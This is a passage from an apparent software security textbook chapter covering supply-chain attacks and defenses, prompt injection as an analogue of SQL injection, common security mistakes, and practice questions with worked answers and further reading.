These are not hypothetical. In 2018 a widely used npm package, `event-stream`, was handed to a new maintainer who added code targeting a cryptocurrency wallet. In 2020, attackers compromised the build system of SolarWinds and shipped a backdoor inside signed updates to thousands of organizations. In 2024, a backdoor was found in the `xz` compression library after a contributor had spent years earning maintainer trust.

Defenses:

- **Pin exact versions with a lockfile, and verify hashes.** A build should use the bytes you reviewed, not whatever is newest today.
- **Keep dependencies few.** Every package is a party you have chosen to trust.
- **Update deliberately.** Use automated tools to learn about known vulnerabilities and propose updates, and review what changes.
- **Know what you ship.** A software bill of materials (SBOM) lists every component, so that when a vulnerability is announced you can answer "are we affected?" in minutes.
- **Protect the pipeline.** CI systems hold deployment credentials and run third-party code, which makes them a prime target. Give jobs minimal permissions, pin third-party actions to exact commits, and keep secrets away from jobs that build untrusted pull requests.
- **Verify provenance.** Signed artifacts and frameworks such as SLSA let you check that a package was built from the source it claims, by the pipeline it claims.

## Prompt injection: an old flaw in a new interpreter

Language models add a new interpreter with the oldest weakness in this chapter. A model receives its instructions and its data in the same channel, as text, and it has no reliable way to tell them apart. If an application puts a web page, an email or a document into a prompt, text inside that content can be read as instructions. That is **prompt injection**, and structurally it is the same flaw as SQL injection: data crossing into the control channel.

The difference is that no equivalent of the parameterized query exists yet. There is no mechanism that guarantees a model will treat a span of text purely as data. So the defenses come from the other sections of this chapter:

- **Treat everything the model reads, and everything it outputs, as untrusted.**
- **Least privilege for tools.** An agent that can read your email and also send email is a confused deputy waiting to happen. Limit what each tool can do and what data it can reach.
- **Require human approval** for actions that are costly or cannot be undone.
- **Watch the exits.** Injected instructions usually aim to send data somewhere. Control where an agent can make requests.

[Evaluating agents, safety and prompt injection](../agents/evaluation-and-safety) treats this in depth.

## Common traps

- **Checking permissions only in the user interface.** The server must check every request.
- **Checking the action and not the object.** "May view invoices" is not "may view this invoice".
- **Fast hashes for passwords**, or encryption instead of hashing.
- **Building queries, commands or HTML by string concatenation.**
- **Treating base64 or a JWT payload as secret.** Both are readable.
- **Long-lived tokens with no revocation path.**
- **Comparing secrets with `==`**, and generating them with a non-cryptographic random generator.
- **Disabling TLS certificate verification** to silence an error.
- **Secrets in the repository, in logs or in URLs.**
- **Wildcard permissions** because narrowing them was tedious.
- **Verbose error messages** that show stack traces, queries or internal addresses to the user.
- **Assuming the internal network is safe.** Once one machine is compromised, the attacker is inside it.
- **Inventing a cryptographic scheme** when a standard one exists.

## Explain it simply

Think of a building. Authentication is the guard checking your ID at the door. Authorization is whether your badge opens this particular room, and the most common mistake is a guard who checks IDs carefully at the entrance and then lets everyone into every room. Password hashing is the building keeping only an imprint of your key, deliberately slow to test, so that a thief who steals the imprints still has to grind through guesses one at a time. A session is the wristband you get after showing ID, so you do not have to show it at every door. OAuth is a valet key: it lets the parking attendant drive your car without opening the trunk, and you can cancel it without changing your own key. Encryption is a sealed envelope, a signature is a wax seal that proves who sent it, and TLS is a courier service that does both and checks the recipient's identity first. Most break-ins do not pick the lock. They walk through a door someone forgot to close, hand the guard a note that says "let me in" and the guard obeys it, or find a key taped under the mat. Good security is mostly closing those doors, and arranging things so that one open door does not lead to the whole building.

## Practice questions

1. What is the difference between authentication and authorization? Give an example of a bug in each.
2. Name the six STRIDE threats and the property each one violates.
3. Why is `sha256(password)` a poor way to store passwords? What two things does a function such as Argon2id or bcrypt add, and which attack does each defeat?
4. Compare server-side sessions and JWTs. Which is easier to revoke, and how do systems that use JWTs deal with that?
5. In the OAuth authorization code flow, why does the app receive a code first and not the token directly? What do `state` and PKCE each protect against?
6. What does OpenID Connect add to OAuth, and which token is meant for whom?
7. When would you use a MAC and when a digital signature?
8. What three things does a TLS handshake accomplish, and what does a certificate prove?
9. Explain how a parameterized query prevents SQL injection, and why stripping quote characters from input is not an equivalent fix.
10. Distinguish XSS, CSRF and SSRF by saying, for each, whose trust is being abused.
11. An API key was committed to a public repository and removed in the next commit five minutes later. What must be done, and why?
12. Why is prompt injection described as the same class of flaw as SQL injection, and why is it harder to fix?

::: details Answers
1. Authentication establishes who the caller is. Authorization decides what that caller may do. An authentication bug: session IDs that are predictable, so an attacker can become another user. An authorization bug: any logged-in user can open `/invoices/1042` regardless of who owns it.
2. Spoofing (authentication), tampering (integrity), repudiation (accountability), information disclosure (confidentiality), denial of service (availability), elevation of privilege (authorization).
3. It is fast and unsalted, so identical passwords share a hash, precomputed tables work, and GPUs can try billions of guesses per second. A per-user salt defeats precomputed tables and hides shared passwords. A tunable, memory-hard work factor makes each guess expensive and defeats brute force on parallel hardware.
4. A session is a random ID that the server looks up, so deleting the record revokes it at once. A JWT is self-contained and valid until it expires, so it needs no lookup but cannot easily be revoked. Systems use short-lived access tokens together with a revocable refresh token stored on the server.
5. The redirect passes through the browser, where URLs leak into history, logs and referrer headers. A short-lived, single-use code is exchanged for tokens over a direct server-to-server connection. `state` binds the response to the request the app started, which blocks login CSRF. PKCE makes an intercepted code useless without the verifier that never left the app.
6. Authentication. It adds an ID token, a signed JWT saying who the user is, for which client, from which issuer. The ID token is for the client application. The access token is for the resource server.
7. A MAC when the parties share a key and trust each other, typically when the same service creates and checks the value: it is fast. A signature when verifiers must not be able to forge, or when proof of origin is needed for third parties, such as software updates or tokens checked by many services.
8. It agrees on a shared secret by key exchange, authenticates the server, and switches to symmetric authenticated encryption. A certificate proves that a certificate authority trusted by the client vouches that this public key belongs to this domain name.
9. The query structure and the values travel separately, so a value is never parsed as SQL and cannot change the query's structure, whatever it contains. Stripping characters still mixes data into code and relies on listing every dangerous input, which fails on encodings and cases nobody thought of.
10. XSS abuses the user's trust in the site: the attacker's script runs inside the site's pages. CSRF abuses the site's trust in the user's browser: a request sent with the user's cookies is assumed to be intended. SSRF abuses the internal network's trust in the server: the server is made to send requests to places only it can reach.
11. Rotate it at once: issue a new key and disable the old one. The key is in the repository's history and may already have been copied by automated scanners, so removing the line protects nothing. Then check the logs for use of the old key.
12. In both, untrusted data is placed into a channel that an interpreter reads as instructions. SQL has a complete fix, parameterized queries, that separates the two channels. A language model takes instructions and data as one stream of text and offers no guaranteed separation, so the risk has to be contained with least privilege, approval steps and limits on what the model's output can cause.
:::

## Further reading

- [OWASP Top 10](https://owasp.org/www-project-top-ten/) and the [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/) by the OWASP Foundation (Creative Commons Attribution-ShareAlike). Used here for coverage. See in particular the cheat sheets on password storage, authentication, session management, SQL injection prevention, XSS prevention, CSRF prevention and SSRF prevention.
- [Threat Modeling Manifesto](https://www.threatmodelingmanifesto.org/). The four questions and the values behind them.
- [NIST SP 800-63B: Digital Identity Guidelines](https://pages.nist.gov/800-63-3/sp800-63b.html). Public-domain guidance on passwords and authenticators.
- [RFC 6749: The OAuth 2.0 Authorization Framework](https://datatracker.ietf.org/doc/html/rfc6749), [RFC 7636: PKCE](https://datatracker.ietf.org/doc/html/rfc7636) and [RFC 9700: Best Current Practice for OAuth 2.0 Security](https://datatracker.ietf.org/doc/html/rfc9700).
- [OpenID Connect Core 1.0](https://openid.net/specs/openid-connect-core-1_0.html) and [RFC 7519: JSON Web Token](https://datatracker.ietf.org/doc/html/rfc7519).
- [MDN Web Docs: Web security](https://developer.mozilla.org/en-US/docs/Web/Security) by Mozilla contributors (CC BY-SA 2.5). Cookies, Content Security Policy, same-origin policy.
- [Cryptographic Right Answers](https://www.latacora.com/blog/cryptographic-right-answers/) by Latacora. Which primitive to pick for each job.
- [SLSA: Supply-chain Levels for Software Artifacts](https://slsa.dev/). A framework for build integrity and provenance.
- [Python documentation: `secrets`](https://docs.python.org/3/library/secrets.html), [`hashlib`](https://docs.python.org/3/library/hashlib.html) and [`hmac`](https://docs.python.org/3/library/hmac.html).
